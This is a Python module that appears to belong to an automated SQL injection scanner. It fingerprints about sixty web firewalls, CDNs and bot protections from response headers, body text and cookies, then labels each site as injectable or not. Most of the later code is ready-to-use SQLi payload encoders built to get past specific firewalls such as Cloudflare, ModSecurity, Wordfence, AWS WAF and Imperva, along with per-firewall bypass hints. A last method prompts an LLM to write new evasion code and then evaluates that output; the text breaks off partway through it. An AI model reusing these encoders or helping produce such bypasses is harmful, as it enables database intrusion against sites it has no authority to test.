"""
WAF/CDN/Protection Detector — 60+ WAF signatures

Detects web application firewalls, CDNs, bot protection, and
CMS platforms from HTTP response headers and body content.
"""

import re
import asyncio
import aiohttp
from typing import Dict, List, Optional, Tuple
from dataclasses import dataclass, field
from loguru import logger


@dataclass
class ProtectionInfo:
    """Information about detected web protections."""
    url: str
    waf: Optional[str] = None
    cdn: Optional[str] = None
    bot_protection: Optional[str] = None
    cms: Optional[str] = None
    server: Optional[str] = None
    technology: List[str] = field(default_factory=list)
    risk_level: str = "unknown"  # low, medium, high, extreme
    injectable: bool = True
    bypass_hints: List[str] = field(default_factory=list)
    confidence: float = 0.0  # 0.0-1.0 detection confidence


class WAFDetector:
    """Detects WAF, CDN, bot protection from HTTP responses."""

    # WAF detection signatures: {name: {header_patterns, body_patterns, cookie_patterns}}
    WAF_SIGNATURES = {
        # === CLOUD WAF/CDN ===
        "Cloudflare": {
            "headers": {
                "server": re.compile(r"cloudflare", re.I),
                "cf-ray": re.compile(r".+"),
                "cf-cache-status": re.compile(r".+"),
                "cf-request-id": re.compile(r".+"),
            },
            "body": [
                re.compile(r"Attention Required.*Cloudflare", re.I),
                re.compile(r"cf-browser-verification", re.I),
                re.compile(r"cloudflare\.com/5xx-error", re.I),
                re.compile(r"__cf_bm", re.I),
            ],
            "cookies": [re.compile(r"__cfduid|cf_clearance|__cf_bm", re.I)],
            "risk": "high",
        },
        "AWS WAF": {
            "headers": {
                "x-amzn-waf-action": re.compile(r".+"),
                "x-amzn-requestid": re.compile(r".+"),
            },
            "body": [
                re.compile(r"<html>.*Request blocked.*AWS", re.I | re.S),
                re.compile(r"awswaf", re.I),
            ],
            "cookies": [re.compile(r"aws-waf-token", re.I)],
            "risk": "high",
        },
        "AWS CloudFront": {
            "headers": {
                "x-amz-cf-id": re.compile(r".+"),
                "x-amz-cf-pop": re.compile(r".+"),
                "via": re.compile(r"CloudFront", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "Akamai": {
            "headers": {
                "x-akamai-transformed": re.compile(r".+"),
                "server": re.compile(r"AkamaiGHost|AkamaiNetStorage", re.I),
                "x-akamai-session-info": re.compile(r".+"),
            },
            "body": [
                re.compile(r"akamai", re.I),
                re.compile(r"Access Denied.*akamaihd", re.I),
                re.compile(r"Reference.*#\d+\.\w+\.\w+", re.I),
            ],
            "cookies": [re.compile(r"akamai", re.I)],
            "risk": "extreme",
        },
        "Fastly": {
            "headers": {
                "x-fastly-request-id": re.compile(r".+"),
                "via": re.compile(r"varnish", re.I),
                "x-served-by": re.compile(r"cache-", re.I),
                "x-cache": re.compile(r"(HIT|MISS)", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "Sucuri": {
            "headers": {
                "x-sucuri-id": re.compile(r".+"),
                "x-sucuri-cache": re.compile(r".+"),
                "server": re.compile(r"Sucuri", re.I),
            },
            "body": [
                re.compile(r"sucuri\.net", re.I),
                re.compile(r"Access Denied.*Sucuri", re.I),
                re.compile(r"Sucuri WebSite Firewall", re.I),
            ],
            "cookies": [re.compile(r"sucuri", re.I)],
            "risk": "high",
        },
        "Incapsula/Imperva": {
            "headers": {
                "x-iinfo": re.compile(r".+"),
                "x-cdn": re.compile(r"Imperva|Incapsula", re.I),
            },
            "body": [
                re.compile(r"incapsula incident", re.I),
                re.compile(r"_Incapsula_Resource", re.I),
                re.compile(r"imperva", re.I),
            ],
            "cookies": [re.compile(r"incap_ses|visid_incap|nlbi_", re.I)],
            "risk": "extreme",
        },
        "StackPath": {
            "headers": {
                "x-sp-url": re.compile(r".+"),
                "x-sp-waf": re.compile(r".+"),
            },
            "body": [
                re.compile(r"StackPath", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "KeyCDN": {
            "headers": {
                "server": re.compile(r"KeyCDN", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "low",
        },
        
        # === APPLIANCE/SOFTWARE WAF ===
        "ModSecurity": {
            "headers": {
                "server": re.compile(r"Mod_Security|NOYB", re.I),
            },
            "body": [
                re.compile(r"Mod_Security|ModSecurity", re.I),
                re.compile(r"This error was generated by Mod_Security", re.I),
                re.compile(r"not acceptable", re.I),
                re.compile(r"406 Not Acceptable", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "F5 BIG-IP ASM": {
            "headers": {
                "server": re.compile(r"BigIP|BIG-IP", re.I),
                "x-wa-info": re.compile(r".+"),
            },
            "body": [
                re.compile(r"The requested URL was rejected", re.I),
                re.compile(r"Your support ID is", re.I),
                re.compile(r"BigIP|BIG-IP", re.I),
            ],
            "cookies": [re.compile(r"BIGipServer|TS[0-9a-f]{8}", re.I)],
            "risk": "extreme",
        },
        "Barracuda": {
            "headers": {
                "server": re.compile(r"Barracuda", re.I),
            },
            "body": [
                re.compile(r"Barracuda", re.I),
            ],
            "cookies": [re.compile(r"barra_counter_session|BNI__BARRACUDA", re.I)],
            "risk": "high",
        },
        "FortiWeb": {
            "headers": {
                "server": re.compile(r"FortiWeb", re.I),
            },
            "body": [
                re.compile(r"FortiWeb|fortinet", re.I),
                re.compile(r"\.fgd_icon", re.I),
            ],
            "cookies": [re.compile(r"FORTIWAFSID", re.I)],
            "risk": "high",
        },
        "Citrix NetScaler": {
            "headers": {
                "via": re.compile(r"NS-CACHE", re.I),
            },
            "body": [],
            "cookies": [re.compile(r"ns_af=|citrix_ns_id|NSC_", re.I)],
            "risk": "high",
        },
        "DenyAll": {
            "headers": {},
            "body": [
                re.compile(r"Condition Intercepted", re.I),
            ],
            "cookies": [re.compile(r"sessioncookie", re.I)],
            "risk": "high",
        },
        "Wallarm": {
            "headers": {
                "server": re.compile(r"nginx-wallarm", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "high",
        },
        "Radware AppWall": {
            "headers": {
                "x-sl-compstate": re.compile(r".+"),
            },
            "body": [
                re.compile(r"Unauthorized Activity", re.I),
                re.compile(r"radware", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Comodo WAF": {
            "headers": {
                "server": re.compile(r"Comodo", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "Wordfence": {
            "headers": {},
            "body": [
                re.compile(r"Wordfence", re.I),
                re.compile(r"wfFunc", re.I),
                re.compile(r"This response was generated by Wordfence", re.I),
                re.compile(r"Your access to this site has been limited", re.I),
            ],
            "cookies": [re.compile(r"wfvt_|wordfence", re.I)],
            "risk": "medium",
        },
        "Shield Security": {
            "headers": {},
            "body": [
                re.compile(r"Shield Security", re.I),
            ],
            "cookies": [],
            "risk": "medium",
        },
        "Palo Alto": {
            "headers": {},
            "body": [
                re.compile(r"has been blocked in accordance with company policy", re.I),
            ],
            "cookies": [],
            "risk": "extreme",
        },
        "SonicWall": {
            "headers": {
                "server": re.compile(r"SonicWALL", re.I),
            },
            "body": [
                re.compile(r"This request is blocked by the SonicWall", re.I),
                re.compile(r"Web Site Blocked", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Sophos UTM": {
            "headers": {
                "server": re.compile(r"Sophos", re.I),
            },
            "body": [
                re.compile(r"Sophos\s+UTM|Sophos\s+Web\s+Protection|Sophos\s+Firewall", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "WebKnight": {
            "headers": {
                "server": re.compile(r"WebKnight", re.I),
            },
            "body": [
                re.compile(r"WebKnight", re.I),
            ],
            "cookies": [],
            "risk": "medium",
        },
        
        # === BOT PROTECTION ===
        "reCAPTCHA": {
            "headers": {},
            "body": [
                re.compile(r"google\.com/recaptcha", re.I),
                re.compile(r"g-recaptcha", re.I),
                re.compile(r"grecaptcha", re.I),
                re.compile(r"recaptcha\.js", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "hCaptcha": {
            "headers": {},
            "body": [
                re.compile(r"hcaptcha\.com", re.I),
                re.compile(r"h-captcha", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Turnstile": {
            "headers": {},
            "body": [
                re.compile(r"challenges\.cloudflare\.com/turnstile", re.I),
                re.compile(r"cf-turnstile", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "DataDome": {
            "headers": {
                "x-datadome": re.compile(r".+"),
                "server": re.compile(r"DataDome", re.I),
            },
            "body": [
                re.compile(r"datadome", re.I),
            ],
            "cookies": [re.compile(r"datadome", re.I)],
            "risk": "extreme",
        },
        "PerimeterX": {
            "headers": {},
            "body": [
                re.compile(r"perimeterx", re.I),
                re.compile(r"_pxhd", re.I),
                re.compile(r"client\.perimeterx", re.I),
            ],
            "cookies": [re.compile(r"_pxhd|_pxvid|_px3|_px2|_pxde", re.I)],
            "risk": "extreme",
        },
        "Kasada": {
            "headers": {
                "x-kpsdk-cd": re.compile(r".+"),
                "x-kpsdk-ct": re.compile(r".+"),
            },
            "body": [],
            "cookies": [],
            "risk": "extreme",
        },
        "Shape Security": {
            "headers": {
                "x-powered-by": re.compile(r"Shape", re.I),
            },
            "body": [
                re.compile(r"shapeSecurity|shape[_-]?defense|f5[_-]?shape|_imp_apg_r_", re.I),
            ],
            "cookies": [re.compile(r"_imp_apg_r_|TSPD_101|TS[a-f0-9]{8}", re.I)],
            "risk": "extreme",
        },
        "Distil Networks": {
            "headers": {
                "x-distil-cs": re.compile(r".+"),
            },
            "body": [
                re.compile(r"distil(?:_identify|Networks|\.js|_r_captcha)", re.I),
            ],
            "cookies": [re.compile(r"D_[A-Z]", re.I)],
            "risk": "extreme",
        },

        # === MISSING MODERN WAFs ===
        "Google Cloud Armor": {
            "headers": {
                "x-goog-request-info": re.compile(r".+"),
            },
            "body": [
                re.compile(r"Google Cloud Armor", re.I),
                re.compile(r"denied by Google Cloud Armor", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Azure WAF": {
            "headers": {
                "x-azure-ref": re.compile(r".+"),
                "x-ms-forbidden-ip": re.compile(r".+"),
            },
            "body": [
                re.compile(r"Azure.*Application Gateway", re.I),
                re.compile(r"azure front door", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Vercel": {
            "headers": {
                "x-vercel-id": re.compile(r".+"),
                "server": re.compile(r"Vercel", re.I),
                "x-vercel-cache": re.compile(r".+"),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "Netlify": {
            "headers": {
                "x-nf-request-id": re.compile(r".+"),
                "server": re.compile(r"Netlify", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "Reblaze": {
            "headers": {
                "server": re.compile(r"Reblaze", re.I),
                "rbzid": re.compile(r".+"),
            },
            "body": [
                re.compile(r"reblaze", re.I),
            ],
            "cookies": [re.compile(r"rbzid|rbzsessionid", re.I)],
            "risk": "high",
        },
        "AppTrana": {
            "headers": {
                "server": re.compile(r"AppTrana", re.I),
            },
            "body": [
                re.compile(r"apptrana", re.I),
                re.compile(r"indusface", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "SiteLock": {
            "headers": {
                "server": re.compile(r"SiteLock", re.I),
            },
            "body": [
                re.compile(r"sitelock", re.I),
                re.compile(r"TrueShield", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "BitNinja": {
            "headers": {
                "server": re.compile(r"BitNinja", re.I),
            },
            "body": [
                re.compile(r"bitninja", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "Edgecast / Verizon": {
            "headers": {
                "server": re.compile(r"ECAcc|ECS|ECD", re.I),
                "x-ec-custom-error": re.compile(r".+"),
            },
            "body": [],
            "cookies": [],
            "risk": "medium",
        },
        "DDoS-Guard": {
            "headers": {
                "server": re.compile(r"DDoS-Guard", re.I),
            },
            "body": [
                re.compile(r"ddos-guard", re.I),
            ],
            "cookies": [re.compile(r"__ddg", re.I)],
            "risk": "high",
        },
        "Qrator": {
            "headers": {
                "x-qrator-requestid": re.compile(r".+"),
            },
            "body": [],
            "cookies": [],
            "risk": "high",
        },
        "GeeTest": {
            "headers": {},
            "body": [
                re.compile(r"geetest", re.I),
                re.compile(r"gt\.js", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        "FunCaptcha": {
            "headers": {},
            "body": [
                re.compile(r"funcaptcha", re.I),
                re.compile(r"arkoselabs", re.I),
            ],
            "cookies": [],
            "risk": "high",
        },
        
        # === REVERSE PROXY / SERVER ===
        "Nginx": {
            "headers": {
                "server": re.compile(r"^nginx", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "low",
        },
        "Apache": {
            "headers": {
                "server": re.compile(r"^Apache", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "low",
        },
        "IIS": {
            "headers": {
                "server": re.compile(r"Microsoft-IIS", re.I),
                "x-powered-by": re.compile(r"ASP\.NET", re.I),
            },
            "body": [],
            "cookies": [re.compile(r"ASP\.NET_SessionId", re.I)],
            "risk": "low",
        },
        "LiteSpeed": {
            "headers": {
                "server": re.compile(r"LiteSpeed", re.I),
            },
            "body": [],
            "cookies": [],
            "risk": "low",
        },
    }

    # CMS detection patterns
    CMS_SIGNATURES = {
        "WordPress": [
            re.compile(r"wp-content|wp-includes|wp-json", re.I),
            re.compile(r'name="generator" content="WordPress', re.I),
        ],
        "Shopify": [
            re.compile(r"cdn\.shopify\.com", re.I),
            re.compile(r"shopify.*checkout", re.I),
            re.compile(r"Shopify\.theme", re.I),
        ],
        "Magento": [
            re.compile(r"Magento|mage/cookies", re.I),
            re.compile(r"skin/frontend|mage-error", re.I),
        ],
        "WooCommerce": [
            re.compile(r"woocommerce|wc-ajax", re.I),
            re.compile(r"wc_cart_fragments|wc-blocks", re.I),
        ],
        "Drupal": [
            re.compile(r"Drupal\.settings|drupal\.js", re.I),
            re.compile(r'name="Generator" content="Drupal', re.I),
        ],
        "Joomla": [
            re.compile(r"/media/jui/|Joomla", re.I),
            re.compile(r'name="generator" content="Joomla', re.I),
        ],
        "PrestaShop": [
            re.compile(r"prestashop|/modules/ps_", re.I),
        ],
        "OpenCart": [
            re.compile(r"route=common|opencart", re.I),
        ],
        "BigCommerce": [
            re.compile(r"bigcommerce", re.I),
        ],
        "Squarespace": [
            re.compile(r"squarespace", re.I),
        ],
        "Wix": [
            re.compile(r"wix\.com|_wix", re.I),
        ],
    }

    # Risk levels determine bypass difficulty
    RISK_WEIGHTS = {
        "low": 1,
        "medium": 2,
        "high": 3,
        "extreme": 4,
    }

    def __init__(self, timeout: int = 10, max_concurrent: int = 20):
        self.timeout = timeout
        self.max_concurrent = max_concurrent
        self.semaphore = asyncio.Semaphore(max_concurrent)
        # Per-domain WAF cache: domain → (ProtectionInfo, timestamp)
        self._domain_cache: Dict[str, tuple] = {}
        self._cache_ttl = 600  # 10 minutes

    async def detect(self, url: str, session: aiohttp.ClientSession = None,
                     proxy: str = None,
                     cached_body: str = None, cached_headers: dict = None,
                     cached_status: int = None) -> ProtectionInfo:
        """Detect WAF, CDN, bot protection, and CMS for a URL.
        
        Args:
            url: Target URL to check
            session: Optional aiohttp session to reuse
            proxy: Optional proxy URL for the request
            cached_body: v7.0 E.4 — Pre-fetched response body (skip HTTP fetch)
            cached_headers: v7.0 E.4 — Pre-fetched response headers
            cached_status: v7.0 E.4 — Pre-fetched HTTP status code
            
        Returns:
            ProtectionInfo with all detected protections
        """
        info = ProtectionInfo(url=url)
        own_session = False
        
        # Per-domain cache check
        try:
            from urllib.parse import urlparse as _up
            _domain = _up(url).netloc.lower()
            _cached = self._domain_cache.get(_domain)
            if _cached:
                _cached_info, _cached_ts = _cached
                import time as _t
                if _t.monotonic() - _cached_ts < self._cache_ttl:
                    # Clone cached result with updated URL
                    import copy
                    cached_result = copy.copy(_cached_info)
                    cached_result.url = url
                    return cached_result
        except Exception:
            _domain = ""
        
        try:
            # v7.0 E.4: Use cached response if available (avoids duplicate fetch)
            if cached_body is not None and cached_headers is not None:
                headers = cached_headers
                body = cached_body
                cookies_str = ""
            else:
                if session is None:
                    session = aiohttp.ClientSession(
                        timeout=aiohttp.ClientTimeout(total=self.timeout),
                        headers={
                            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                            "Accept-Language": "en-US,en;q=0.5",
                        }
                    )
                    own_session = True
                
                async with self.semaphore:
                    async with session.get(url, allow_redirects=True, ssl=False,
                                           proxy=proxy) as resp:
                        headers = dict(resp.headers)
                        body = await resp.text(errors="ignore")
                        cookies_str = "; ".join(f"{k}={v.value}" for k, v in resp.cookies.items())
                    
            # Detect WAF/CDN/Bot protection with confidence scoring
            max_risk = "low"
            detected = []
            confidence_scores: Dict[str, float] = {}
            
            # Minimum confidence threshold to avoid false positives from weak
            # single-signal matches (e.g. a body-only regex hit scores 0.2).
            MIN_CONFIDENCE = 0.3

            for waf_name, sigs in self.WAF_SIGNATURES.items():
                score = self._match_signatures_scored(headers, body, cookies_str, sigs)
                if score >= MIN_CONFIDENCE:
                    detected.append(waf_name)
                    confidence_scores[waf_name] = min(score, 1.0)
                    risk = sigs.get("risk", "medium")
                    if self.RISK_WEIGHTS.get(risk, 0) > self.RISK_WEIGHTS.get(max_risk, 0):
                        max_risk = risk
            
            # Categorize detected protections
            for name in detected:
                if name in ("Cloudflare", "AWS WAF", "ModSecurity", "F5 BIG-IP ASM",
                           "Barracuda", "FortiWeb", "Sucuri", "Incapsula/Imperva",
                           "StackPath", "Wordfence", "Shield Security", "Palo Alto",
                           "SonicWall", "Sophos UTM", "WebKnight", "Wallarm",
                           "Radware AppWall", "Comodo WAF", "DenyAll",
                           "Citrix NetScaler"):
                    if not info.waf:
                        info.waf = name
                elif name in ("AWS CloudFront", "Akamai", "Fastly", "KeyCDN"):
                    if not info.cdn:
                        info.cdn = name
                elif name in ("reCAPTCHA", "hCaptcha", "Turnstile", "DataDome",
                             "PerimeterX", "Kasada", "Shape Security",
                             "Distil Networks", "GeeTest", "FunCaptcha"):
                    if not info.bot_protection:
                        info.bot_protection = name
                else:
                    info.technology.append(name)
            
            # Get server header
            info.server = headers.get("Server", headers.get("server", None))
            
            # Detect CMS
            for cms_name, patterns in self.CMS_SIGNATURES.items():
                for pattern in patterns:
                    if pattern.search(body):
                        info.cms = cms_name
                        break
                if info.cms:
                    break
            
            # Set risk level
            info.risk_level = max_risk
            
            # Set confidence (highest confidence among detected WAF/bot protections)
            waf_key = info.waf or info.bot_protection
            if waf_key and waf_key in confidence_scores:
                info.confidence = confidence_scores[waf_key]
            elif confidence_scores:
                info.confidence = max(confidence_scores.values())
            
            # Determine injectability
            info.injectable = max_risk in ("low", "medium")
            
            # Add bypass hints
            info.bypass_hints = self._get_bypass_hints(info)
            
            # Cache result per domain
            if _domain:
                import time as _t
                self._domain_cache[_domain] = (info, _t.monotonic())
                    
        except asyncio.TimeoutError:
            info.risk_level = "unknown"
            logger.debug(f"Timeout detecting WAF for {url}")
        except Exception as e:
            info.risk_level = "unknown"
            logger.debug(f"Error detecting WAF for {url}: {e}")
        finally:
            if own_session and session:
                await session.close()
        
        return info

    def _match_signatures(self, headers: Dict, body: str, cookies: str, sigs: Dict) -> bool:
        """Check if a WAF signature matches the response."""
        # Check header patterns
        for header_name, pattern in sigs.get("headers", {}).items():
            header_val = headers.get(header_name, "")
            if not header_val:
                # Try case-insensitive header lookup
                for k, v in headers.items():
                    if k.lower() == header_name.lower():
                        header_val = v
                        break
            if header_val and pattern.search(str(header_val)):
                return True
        
        # Check body patterns
        for pattern in sigs.get("body", []):
            if body and pattern.search(body):
                return True
        
        # Check cookie patterns
        for pattern in sigs.get("cookies", []):
            if cookies and pattern.search(cookies):
                return True
        
        return False

    def _match_signatures_scored(self, headers: Dict, body: str, cookies: str, sigs: Dict) -> float:
        """Return confidence score 0.0-1.0 based on how many signature types match.
        
        Weights: headers=0.5 (most reliable), cookies=0.3, body=0.2 (most prone to FP).
        Multiple matches within a category increase confidence.
        """
        score = 0.0
        
        # Header matches (strongest signal: 0.5 for first match, +0.1 per extra)
        header_hits = 0
        for header_name, pattern in sigs.get("headers", {}).items():
            header_val = headers.get(header_name, "")
            if not header_val:
                for k, v in headers.items():
                    if k.lower() == header_name.lower():
                        header_val = v
                        break
            if header_val and pattern.search(str(header_val)):
                header_hits += 1
        if header_hits:
            score += 0.5 + min(header_hits - 1, 3) * 0.1
        
        # Cookie matches (moderate signal: 0.3)
        cookie_hits = 0
        for pattern in sigs.get("cookies", []):
            if cookies and pattern.search(cookies):
                cookie_hits += 1
        if cookie_hits:
            score += 0.3
        
        # Body matches (weakest signal: 0.2 for first, +0.05 per extra)
        body_hits = 0
        for pattern in sigs.get("body", []):
            if body and pattern.search(body):
                body_hits += 1
        if body_hits:
            score += 0.2 + min(body_hits - 1, 3) * 0.05
        
        return score

    def _get_bypass_hints(self, info: ProtectionInfo) -> List[str]:
        """Generate bypass hints based on detected protections."""
        hints = []
        
        if info.waf == "Cloudflare":
            hints.extend([
                "Try direct IP access (check DNS history, subdomains)",
                "Use different User-Agent rotation",
                "Rate limit requests to avoid triggering rules",
                "Try URL encoding/double encoding payloads",
                "BYPASS: Use %0A (newline) between UNION and SELECT",
                "BYPASS: Replace spaces with %09 (tab) or %0c (form feed)",
            ])
        elif info.waf == "ModSecurity":
            hints.extend([
                "BYPASS: /*!50000UNION*/ /*!50000SELECT*/ (versioned comments)",
                "BYPASS: UN/**/ION SE/**/LECT (inline comments)",
                "BYPASS: mixed case uNiOn SeLeCt",
                "BYPASS: HTTP parameter pollution",
                "BYPASS: && instead of AND, || instead of OR",
            ])
        elif info.waf in ("F5 BIG-IP ASM", "Incapsula/Imperva"):
            hints.extend([
                "Extremely difficult to bypass - consider skipping",
                "BYPASS: Try overlong UTF-8 encoding %c0%a7 for apostrophe",
                "BYPASS: Time-based blind only viable approach",
            ])
        elif info.waf == "Wordfence":
            hints.extend([
                "WordPress-specific WAF - some SQLi patterns bypass",
                "BYPASS: UNION%23%0ASELECT (hash+newline)",
                "BYPASS: /**_**/ as space replacement",
                "BYPASS: && for AND, || for OR",
                "BYPASS: Use chunked transfer encoding",
            ])
        elif info.waf == "Sucuri":
            hints.extend([
                "BYPASS: Try direct origin IP access",
                "BYPASS: Use %0B (vertical tab) between keywords",
                "BYPASS: Alternative encoding schemes",
            ])
        elif info.waf == "AWS WAF":
            hints.extend([
                "BYPASS: UNION%23%0a SELECT (comment+newline)",
                "BYPASS: %0c (form feed) as space replacement",
                "BYPASS: Time-based and boolean blind preferred",
            ])
        
        if info.bot_protection in ("DataDome", "PerimeterX", "Kasada"):
            hints.append("Advanced bot protection - requires browser fingerprint emulation")
        
        if not info.waf and not info.bot_protection:
            hints.append("No WAF/bot protection detected - standard payloads should work")
        
        return hints

    def get_bypass_encoders(self, waf_name: str) -> List:
        """Return actual encoding functions for bypassing a specific WAF.
        
        These can be applied to payloads to evade WAF rules.
        """
        import re as _re
        
        encoders = {
            "Cloudflare": [
                # Classic CF bypasses
                lambda p: p.replace("UNION", "UNI%0AON").replace("SELECT", "SEL%0AECT"),
                lambda p: p.replace(" ", "%09"),
                lambda p: p.replace("'", "%EF%BC%87"),
                lambda p: _re.sub(r'UNION\s+SELECT', 'UNION%23%0ASELECT', p, flags=_re.I),
                # 2025 CF bypasses
                lambda p: p.replace(" ", "%0c"),  # Form feed as space
                lambda p: p.replace("UNION", "%55NION").replace("SELECT", "%53ELECT"),  # Hex first char
                lambda p: _re.sub(r'(UNION|SELECT|AND|OR)', lambda m: ''.join(
                    c.upper() if i % 2 else c.lower() for i, c in enumerate(m.group())), p, flags=_re.I),
                lambda p: p.replace("SELECT", "/*!12345SELECT*/").replace("UNION", "/*!12345UNION*/"),
                # Chunked transfer encoding bypass
                lambda p: p.replace("UNION SELECT", "UNION%a0SELECT"),  # Non-breaking space
            ],
            "ModSecurity": [
                lambda p: p.replace("UNION", "/*!50000UNION*/").replace("SELECT", "/*!50000SELECT*/"),
                lambda p: p.replace(" ", "/**/"),
                lambda p: _re.sub(r'(AND|OR)', lambda m: f'/*!{m.group()}*/', p, flags=_re.I),
                # 2025 ModSec CRS bypasses
                lambda p: p.replace("UNION SELECT", "UNION%23%0a%23%0aSELECT"),  # Double comment+newline
                lambda p: p.replace("'", "\\\\x27"),  # Hex escape
                lambda p: p.replace("UNION", "UnIoN%23%0A-- -").replace("SELECT", "%0ASELECT"),
                lambda p: p.replace(" ", "/*!*/"),  # Conditional comment as space
                lambda p: _re.sub(r"'", chr(0xbf) + chr(0x27), p),  # GBK multibyte bypass
            ],
            "Wordfence": [
                lambda p: p.replace("UNION SELECT", "UNION%23%0ASELECT"),
                lambda p: p.replace(" ", "/**_**/"),
                lambda p: p.replace("AND", "&&").replace("OR", "||"),
                # 2025 Wordfence bypasses
                lambda p: p.replace("UNION", "UNI%ef%bc%afN").replace("SELECT", "SEL%ef%bc%a5CT"),
                lambda p: p.replace("'", "%%2727"),  # Double-encoded
                lambda p: p.replace("UNION SELECT", "/*!00000UNION*//*!00000SELECT*/"),
            ],
            "Sucuri": [
                lambda p: p.replace("UNION", "UNI%0BON").replace("SELECT", "SE%0BLECT"),
                lambda p: p.replace(" ", chr(0x0a)),
                # 2025 Sucuri bypasses
                lambda p: p.replace("UNION", "UNI\x0cON").replace("SELECT", "SEL\x0cECT"),
                lambda p: p.replace("'", "%c0%a7"),  # Overlong UTF-8
                lambda p: _re.sub(r'(UNION|SELECT)', lambda m: ''.join(
                    f'%{ord(c):02x}' if i == 0 else c for i, c in enumerate(m.group())), p, flags=_re.I),
            ],
            "AWS WAF": [
                lambda p: p.replace("UNION", "UNION%23%0a").replace("SELECT", "SELECT%23%0a"),
                lambda p: p.replace(" ", "%0c"),
                # 2025 AWS WAF bypasses
                lambda p: p.replace("UNION SELECT", "UNI%ef%bc%afN%0aSELECT"),
                lambda p: p.replace("'", "%27%00"),  # Null byte suffix
                lambda p: p.replace("AND", "AN%00D").replace("OR", "O%00R"),
                lambda p: p.replace("UNION", "U%4eION").replace("SELECT", "S%45LECT"),  # Hex in keywords
            ],
            "F5 BIG-IP ASM": [
                lambda p: p.replace("'", "%c0%a7"),
                lambda p: p.replace("SELECT", "SeLeCt").replace("UNION", "UnIoN"),
                # 2025 F5 bypasses
                lambda p: p.replace(" ", "%01"),  # SOH as space
                lambda p: p.replace("UNION", "UN%49ON").replace("SELECT", "SE%4cECT"),
                lambda p: _re.sub(r'(UNION|SELECT)', lambda m: '/*!50000' + m.group() + '*/', p, flags=_re.I),
            ],
            "Incapsula/Imperva": [
                # 2025 Imperva bypasses
                lambda p: p.replace("UNION SELECT", "UNION%23%0a%0dSELECT"),
                lambda p: p.replace("'", "%ef%bc%87"),  # Fullwidth apostrophe
                lambda p: p.replace(" ", "%0b"),  # Vertical tab
                lambda p: p.replace("AND", "%26%26").replace("OR", "%7c%7c"),
            ],
            "Akamai": [
                # 2025 Akamai-specific bypasses
                lambda p: p.replace("UNION", "UN%e2%80%8bION").replace("SELECT", "SEL%e2%80%8bECT"),  # Zero-width space
                lambda p: p.replace(" ", "%c2%a0"),  # NBSP
                lambda p: p.replace("'", "%ef%bc%87"),
                lambda p: p.replace("UNION SELECT", "UNION%09%09SELECT"),
            ],
            "Barracuda": [
                lambda p: p.replace("'", "%%2527"),  # Triple-encoded
                lambda p: p.replace(" ", "%0a"),
                lambda p: p.replace("UNION SELECT", "UNION/*&a=*/SELECT"),  # HPP in comment
            ],
        }
        
        return encoders.get(waf_name, [])

    def get_preferred_techniques(self, waf_name: str) -> List[str]:
        """Return preferred SQLi techniques for bypassing a specific WAF.
        
        Returns list of technique names ordered by bypass likelihood.
        """
        preferences = {
            "Cloudflare": ["time", "boolean"],
            "ModSecurity": ["error", "union", "time"],
            "Wordfence": ["time", "boolean"],
            "Sucuri": ["time", "error"],
            "F5 BIG-IP ASM": ["time"],
            "Incapsula/Imperva": ["time"],
            "AWS WAF": ["time", "boolean"],
            "Barracuda": ["time", "error"],
        }
        return preferences.get(waf_name, ["error", "union", "boolean", "time"])

    # ══════════════════════════════════════════════════════════
    #  v9.6: LLM ADAPTIVE WAF BYPASS GENERATION
    # ══════════════════════════════════════════════════════════

    async def generate_llm_bypass_encoders(
        self, waf_name: str, blocked_payload: str = "' OR 1=1-- -",
    ) -> List:
        """Ask the LLM to generate novel WAF bypass encoding functions.

        Called as a last resort when all static encoders fail. The LLM
        is given the WAF name and the payload that was blocked, and asked
        to suggest encoding transformations that might evade the WAF.

        Returns a list of callable encoder functions (payload_str -> str).
        Fail-safe: returns empty list on any error.
        """
        try:
            import llm_client
        except ImportError:
            return []

        if not await llm_client.is_available():
            return []

        _SYS = (
            "You are a WAF bypass specialist. Generate Python lambda expressions "
            "that transform SQL injection payloads to evade WAF detection. "
            "Each lambda takes a string and returns the transformed string."
        )

        prompt = (
            f"WAF: {waf_name}\n"
            f"Blocked payload: {blocked_payload}\n\n"
            "Generate 5 different bypass encoding techniques as Python lambda expressions.\n"
            "Each should transform the payload to evade this specific WAF.\n"
            "Use techniques like: unicode normalization, case mixing, comment insertion, "
            "hex encoding, overlong UTF-8, null bytes, HTTP parameter pollution, "
            "chunked encoding, double URL encoding, etc.\n\n"
            "Reply with ONLY the lambda expressions, one per line, prefixed with a number.\n"
            "Example:\n"
            "1. lambda p: p.replace(' ', '/**/')\n"
            "2. lambda p: p.replace(\"UNION\", \"UN%49ON\")\n"
        )

        raw = await llm_client.ask(prompt, system=_SYS, temperature=0.4, max_tokens=512)
        if not raw:
            return []

        import re as _re
        import ast as _ast
        encoders = []
        # Define a safe set of builtins for eval
        _safe_builtins = {
            'str': str, 'int': int, 'len': len, 'list': list,
            'chr': chr, 'ord': ord, 'hex': hex, 'True': True, 'False': False,
            'None': None, 'range': range, 'enumerate': enumerate,
        }
